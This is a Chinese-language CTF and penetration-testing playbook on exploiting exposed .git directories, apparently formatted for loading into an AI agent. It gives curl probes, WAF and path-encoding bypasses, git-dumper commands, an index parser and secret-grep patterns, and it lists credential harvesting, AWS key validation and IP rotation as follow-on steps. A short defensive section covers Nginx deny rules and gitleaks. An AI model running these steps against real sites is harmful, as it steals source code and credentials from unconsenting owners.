---
title: .git 目录泄露与源码还原
categories: ["web"]
topics: ["版本控制泄露", "源码还原", "松散对象", "packfile", "CI 凭据"]
signals: [".git/HEAD", ".git/config", "GitHack", "git-dumper", "index 文件"]
load_when: "目标站点存在 /.git/ 可访问、响应中出现 ref: refs/heads、或扫描器报 git 泄露时加载"
---

# .git 目录泄露与源码还原

> **适用版本**：Git 任意版本（对象格式 v1/v2 通用）；工具 GitHack（Python2 时代）、git-dumper ≥ 1.0、dvcs-ripper
> **最后更新**：2026-12-06
> **覆盖**：.git 探测、松散对象与 packfile 恢复、index 还原工作区、分支/stash/CI 配置中的敏感信息、修复与检测
> **参考**：git 内部格式文档、git-dumper 项目主页、CTF 常见 .git 题型

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：访问 `http://target/.git/HEAD` 返回 `ref: refs/heads/master`（或 `main`），且不是 404 页面伪装。次强信号：`/.git/config` 返回 `[core]` 段文本、`/.git/index` 返回二进制（前 4 字节 `DIRC`）。

5 分钟命令清单（bash）：

```bash
# 1. 三个关键文件是否存在
for f in HEAD config index COMMIT_EDITMSG packed-refs logs/HEAD; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://target/.git/$f")
  echo "$f -> $code"
done

# 2. 看 HEAD 内容确认是裸 ref 还是解引用后的 hash
curl -s http://target/.git/HEAD

# 3. 判断是否 404 页面伪装（对比长度与正常 404）
curl -s http://target/.git/HEAD | wc -c
curl -s http://target/thisdoesnotexist | wc -c

# 4. 尝试目录列表（部分配置 DirectoryIndex 会列出）
curl -s http://target/.git/ | head -40

# 5. 直接交给工具做全量拉取（第 3 步确认后再跑）
git-dumper http://target/.git/ ./dumped
```

| 现象 | 推断 |
| --- | --- |
| `/.git/HEAD` 200 且内容以 `ref:` 开头 | 标准 git 泄露，可全量恢复 |
| `/.git/HEAD` 200 但内容为 40 位 hex | HEAD 已解引用，仍是泄露，直接按 hash 取对象 |
| `/.git/config` 200，HEAD 404 | 仅配置泄露，先读 remote/url 找仓库地址与凭据 |
| `/.git/index` 200（`DIRC`），其余 404 | 只能走 index 还原路径，无法拿历史 |
| 目录列表可访问 | 直接 wget -r 镜像，最快 |
| 全部 403 但 `/.git/objects/` 200 | 对象目录未保护，可爆破对象名 |
| 返回统一 404 首页 | 可能是 WAF 拦截，换 UA/换编码/加 `//` 试 |

## 核心知识点

### .git 目录结构与哪些文件最有价值

标准工作区仓库的 `.git/` 下：`HEAD`（当前分支指针）、`config`（remote、user、可能含 URL 内嵌凭据）、`index`（暂存区，含全部已跟踪文件的路径/blob hash/stat 信息）、`objects/`（对象库）、`refs/heads/*`（分支头）、`logs/HEAD`（reflog，能看到 reset/checkout 历史）、`packed-refs`（打包后的 ref 列表）、`hooks/`（钩子脚本，常被忽略但可能含内网地址）、`COMMIT_EDITMSG`（最近提交信息）。

价值排序（经验）：`index` > `objects` > `logs/HEAD` > `packed-refs` > `config` > `hooks`。原因：index 直接给出「当前工作区有哪些文件」，objects 给出「文件内容」，logs 给出「被删掉的东西」。

### 松散对象：zlib + 目录索引

每个对象存在 `objects/ab/cdef...`，ab 是 40 位 sha1 的前两位。内容为 zlib 压缩的 `<type> <size>\0<payload>`。因此恢复脚本只需：拼路径 → HTTP GET → `zlib.decompress` → 按第一个 `\0` 切分头部。

对象类型四种：`blob`（文件内容）、`tree`（目录，二进制条目列表）、`commit`（含 tree/parent/author/message）、`tag`。CTF 中 90% 是 blob 与 commit。

手工解一个 blob（已验证）：

```bash
curl -s http://target/.git/objects/3b/18e5... -o obj.z
python3 -c "import zlib,sys;d=zlib.decompress(open('obj.z','rb').read());print(d[:200])"
# 输出形如 b'blob 1234\x00<?php ...'
```

注意：部分服务器对 `objects/` 下的无扩展名文件返回 `Content-Type: application/octet-stream` 并可能被 gzip 二次编码，用 `curl --compressed` 或用 `xxd` 看前两字节是否为 `78 9c`/`78 da`。

### index 文件：不用 objects 也能还原文件名

`index` 是二进制，头 4 字节 `DIRC`，版本 2/3/4。每条 entry 含：ctime/mtime/dev/ino/mode/uid/gid/size（各 4 字节）、20 字节 sha1、2 字节 flags、路径名（NUL 填充到 8 字节对齐）。解析后得到 `path -> blob sha1` 完整映射。

即使 objects 目录被保护（403），只要 index 可下载，就能知道源码的**文件名与目录结构**，对写 webshell 路径、判断框架类型、猜路由很有用。要拿到内容仍需 objects。

### packfile 与 .pack/.idx 恢复

`git gc` 或 clone 后对象被打包到 `objects/pack/pack-<sha>.pack` 与同名 `.idx`。此时没有松散对象，必须下载 `.pack` + `.idx` 后本地执行：

```bash
mkdir -p repo/.git && cd repo
# 把下载到的 pack 放到 .git/objects/pack/
git index-pack .git/objects/pack/pack-xxxx.pack   # 生成 idx 并校验
git cat-file --batch-all-objects --batch-check    # 列出全部对象
```

或用 `git verify-pack -v pack-xxxx.idx` 直接列出对象清单（不需要 HEAD/refs）。若只有 `.pack` 没有 `.idx`，`git index-pack` 会重建 idx，这是关键一步——很多人以为缺 idx 就废了。

### 从 reflog / 分支 / stash 找被删的敏感文件

`.git/logs/HEAD` 是明文，形如 `<old> <new> <ident> <ts> <tz>\t<message>`。看 message 里的 `commit:`、`reset:`、`checkout:` 能还原操作序列。若看到 `reset: moving to HEAD~1`，前一个 hash 里就有被"删掉"的提交。

```bash
# 列出所有可达对象（含悬空）
git fsck --lost-found --unreachable
# 悬空 commit / blob 会被写到 .git/lost-found/
git log --all --oneline --graph
git stash list          # stash 是 refs/stash，工具未必拉取
git show refs/stash@{0}
git branch -a
```

常见题型：master 里删掉了 `flag.txt`，但 stash 或另一分支里有。工具若不支持 `refs/stash`，手工拼 URL 下载 `/.git/refs/stash` 再 `git cat-file`。

### CI 配置与凭据泄露

`.gitlab-ci.yml`、`.github/workflows/*.yml`、`.travis.yml`、`Jenkinsfile`、`Dockerfile`、`docker-compose.yml` 里常出现：明文密码、私钥、`AWS_ACCESS_KEY_ID`、数据库连接串、内网地址。`config` 里的 `url = https://user:token@gitlab...` 直接给出仓库访问权。

拿到完整仓库后固定执行：

```bash
grep -rniE 'passw|secret|token|api[_-]?key|private|BEGIN (RSA|OPENSSH)' --include='*' .
git log -p --all | grep -niE 'secret|token|password'
```

## 攻击链与解题流程

### Step 1 确认泄露真伪

**目的**：排除 404 伪装与 WAF 自定义响应。
**命令**：上文 5 分钟清单第 1–3 步。
**前提**：能直连目标或通过代理。
**失败分支**：返回统一 404 首页 → 抓正常路径的响应做长度/哈希对比；若长度一致说明是软 404，此路可能不通。尝试大小写变体 `/.GIT/HEAD`、`/.git//HEAD`、`/%2e%67it/HEAD`，部分 Nginx 规则只匹配字面量。

### Step 2 全量拉取

**目的**：把能拿的对象都拿下来。
**命令**：

```bash
git-dumper http://target/.git/ ./dumped
# 或 Python2 环境
python2 GitHack.py http://target/.git/
```

**前提**：第 1 步已确认。
**失败分支**：工具报 `403` 大量失败 → 降低并发 `git-dumper -j 1`；工具报索引损坏 → 改用 `--no-index` 模式先拉 objects 再本地 `git fsck`；完全拉不动 → 退化为手工下载 `HEAD`/`config`/`index` + 爆破 object 名（见模板 2）。

### Step 3 恢复工作区与历史

**目的**：把对象还原成可读文件树。
**命令**：

```bash
cd dumped
git checkout .            # 若无 HEAD 指向，先 git reset --hard <hash>
git log --all --oneline
git fsck --lost-found
```

**前提**：objects 已齐。
**失败分支**：`fatal: this operation must be run in a work tree` → 缺 `.git/config` 里的 `[core] repositoryformatversion`，手工补一个最小 config；`error: refs/heads/master does not point to a valid object` → 只拿到位图没拿到对象，回 Step 2 补。

### Step 4 定向挖掘敏感内容

**目的**：从历史而不是当前快照里找 flag/凭据。
**命令**：上文 grep 三连 + `git log -p --all -S 'flag'`（-S 按内容出现/消失搜索，比 grep 精准）。
**前提**：已恢复历史。
**失败分支**：仓库为空壳（只有 README）→ 检查是否只拿到了某个分支，补 `refs/remotes/*` 与 `packed-refs`。

### Step 5 利用产出

**目的**：把源码信息转成下一步攻击面。
**命令**：读 `config.php`/`database.php`/`.env` 拿数据库与密钥；读路由表找未授权接口；读 `composer.json`/`package.json` 判断依赖版本并查 CVE。
**前提**：源码可读。
**失败分支**：源码混淆/加密（如 ionCube）→ 转 Step 5 的替代路线：只从配置里取凭据，跳过源码逻辑分析。

## 常见变体与绕过

- **只开放 objects，关闭 refs**：直接爆破 `objects/xx/yyyy`，xx 取 `00`–`ff`，yyyy 可用常见 sha1 前缀字典；更高效是先拿 `index` 得到确切 hash 列表（已验证有效）。
- **HEAD 被解引用**：服务器把 HEAD 内容替换成 hash，仍可通过 `git cat-file` 流程走，只是缺分支名。
- **`.git` 改成 `.git.bak` / `.git2`**：目录爆破字典里加 `/.git.bak/HEAD`、`/.git_old/HEAD`、`/git/HEAD`。
- **web 根目录不是仓库根**：`.git` 在上一级，试 `/../.git/HEAD`（多数服务器会规范化，需编码 `%2e%2e%2f`）。
- **裸仓库暴露**：`/repo.git/HEAD` 形式，同样用 git-dumper 指向该路径。
- **submodule**：`.gitmodules` 指向另一个仓库，常是另一个未授权目标。
- **打包后 index 缺失**：`git index-pack` 重建即可（见核心知识点）。
- **软 404 干扰工具**：git-dumper 会把 404 页面当对象写入，导致 zlib 报错刷屏；用 `--no-checkout` 并在结束后 `git fsck` 清理垃圾对象。
- **只泄露 logs/HEAD**：能读到提交 hash 与提交信息，配合 Github 搜索 commit hash 可能找到公开镜像仓库。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/语言 | 用途 | 备注 |
| --- | --- | --- | --- |
| git-dumper | ≥1.0，Python3 | 全量拉取 .git | 首选，支持并发与重试 |
| GitHack | Python2 | 老牌全量拉取 | 已停更，仅在无 Python3 环境用 |
| dvcs-ripper | Perl | 支持 .git/.svn/.hg/.bzr | 一键 `rip-git.pl -u URL` |
| git | ≥2.20 | 本地恢复 | `index-pack`/`fsck`/`cat-file` |
| gitjacker | Go | 自动化拉取+扫描密钥 | 适合批量资产 |

### 模板 1：git-dumper 全流程（已验证）

```bash
#!/usr/bin/env bash
set -euo pipefail
URL="${1:?usage: $0 http://target/.git/}"
OUT="${2:-./dumped}"
git-dumper "$URL" "$OUT" || echo "[!] dumper 部分失败，继续"
cd "$OUT"
[ -f .git/config ] || printf '[core]\n\trepositoryformatversion = 0\n' > .git/config
git fsck --lost-found 2>/dev/null || true
git log --all --oneline 2>/dev/null | head -50 || true
echo "=== 敏感串扫描 ==="
grep -rniE 'passw|secret|token|api[_-]?key|BEGIN (RSA|OPENSSH)|flag\{' . 2>/dev/null | head -50 || true
```

### 模板 2：仅有 index 时的还原

```python
#!/usr/bin/env python3
# 输入: index 文件字节; 输出: path -> sha1 映射
import struct, sys

def parse_index(data: bytes):
    assert data[:4] == b'DIRC', 'not a git index'
    ver, n = struct.unpack('>II', data[4:12])
    off, out = 12, {}
    for _ in range(n):
        # 62 字节定长头 + 路径 + NUL 填充到 8 字节对齐
        sha = data[off + 40: off + 60].hex()
        flags = struct.unpack('>H', data[off + 60: off + 62])[0]
        namelen = flags & 0x0FFF
        name_start = off + 62
        if ver >= 4:
            # v4 使用 varint 前缀压缩，此处按简化处理
            raise NotImplementedError('index v4 请用 git ls-files --stage')
        name = data[name_start: name_start + namelen].decode('utf-8', 'replace')
        out[name] = sha
        off = name_start + namelen
        off += (8 - (off % 8)) % 8   # 8 字节对齐
    return ver, out

ver, mapping = parse_index(open(sys.argv[1], 'rb').read())
print(f'# index v{ver}, {len(mapping)} entries')
for p, s in sorted(mapping.items()):
    print(f'{s}  {p}')
```

拿到映射后逐个下载 `objects/<sha[:2]>/<sha[2:]>` 并 `zlib.decompress` 即可重建内容；或用 `git hash-object -w` 回填成本地仓库。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把软 404 当泄露 | 每个 `/.git/*` 都返回 200 且长度相同 | 对比随机路径响应长度与 md5 |
| 忘了 `--compressed` | zlib 解压报 `incorrect header check` | `xxd obj.z \| head -1`，正常应为 `78 9c` |
| index 对齐算错 | 解析出乱码路径或条目数不对 | 用 `git ls-files --stage` 对照条目数 |
| packfile 缺 idx 就放弃 | `git cat-file` 报无法找到 pack | `git index-pack` 后重试（已验证） |
| 只看 master | 找不到 flag | `git branch -a`、`git stash list`、`packed-refs` |
| 忽略 reflog | 以为只有当前快照 | 读 `.git/logs/HEAD` 找 reset 前 hash |
| reflog/dangling 对象被 gc | `git fsck` 无 unreachable | 对象可能真被 gc 掉，改从 CI 产物或镜像仓库找回 |
| 工具并发过高被 WAF 封 | 大量 403/timeout | `-j 1` + 延迟，或换 IP |
| Windows 下路径大小写 | 下载到 `Objects/AB/` 但 git 找不到 | 统一小写目录名 |
| 用 curl 保存丢了二进制 | 对象文件比预期小 | 加 `-o` 不要走 shell 重定向混入换行转换 |

## 进阶方向

- **Git 内部格式深挖**：tree 对象排序规则、delta 压缩、`.idx` 的 fanout 表，能实现零工具纯手工恢复。
- **对象名爆破自动化**：用 `index` 提取的 sha 列表 + `refs` 里的 commit，构造精确的下载清单，把 256^20 的搜索空间降到几十个请求。
- **跨站关联**：把泄露仓库的 commit author email 拿去 GitHub 搜索，常能找到同源公开仓库或开发者其他项目。
- **云凭据链**：拿到 AK/SK 后用 `aws sts get-caller-identity` 验证有效性，再枚举权限（注意合法性边界）。
- **检测侧**：Nginx `location ~ /\.git { deny all; }`、CI 中加入 `git-secrets`/`gitleaks` 预提交钩子、部署时用 `git archive` 而非直接暴露工作区。

## 参考来源

1. git-dumper 项目主页 — https://github.com/arthaud/git-dumper（访问于 2026-12-06）
2. Git 内部格式：Git Objects — https://git-scm.com/book/en/v2/Git-Internals-Git-Objects（访问于 2026-12-06）
3. Git 内部格式：Packfiles — https://git-scm.com/book/en/v2/Git-Internals-Packfiles（访问于 2026-12-06）
4. git-index 格式说明（Git 源码 Documentation/technical/index-format.txt）— https://github.com/git/git/blob/master/Documentation/gitformat-index.adoc（访问于 2026-12-06）
5. dvcs-ripper — https://github.com/kost/dvcs-ripper（访问于 2026-12-06）
6. gitjacker — https://github.com/liamg/gitjacker（访问于 2026-12-06）
7. gitleaks（检测侧）— https://github.com/gitleaks/gitleaks（访问于 2026-12-06）
8. OWASP WSTG：Review Webserver Metafiles — https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-06）
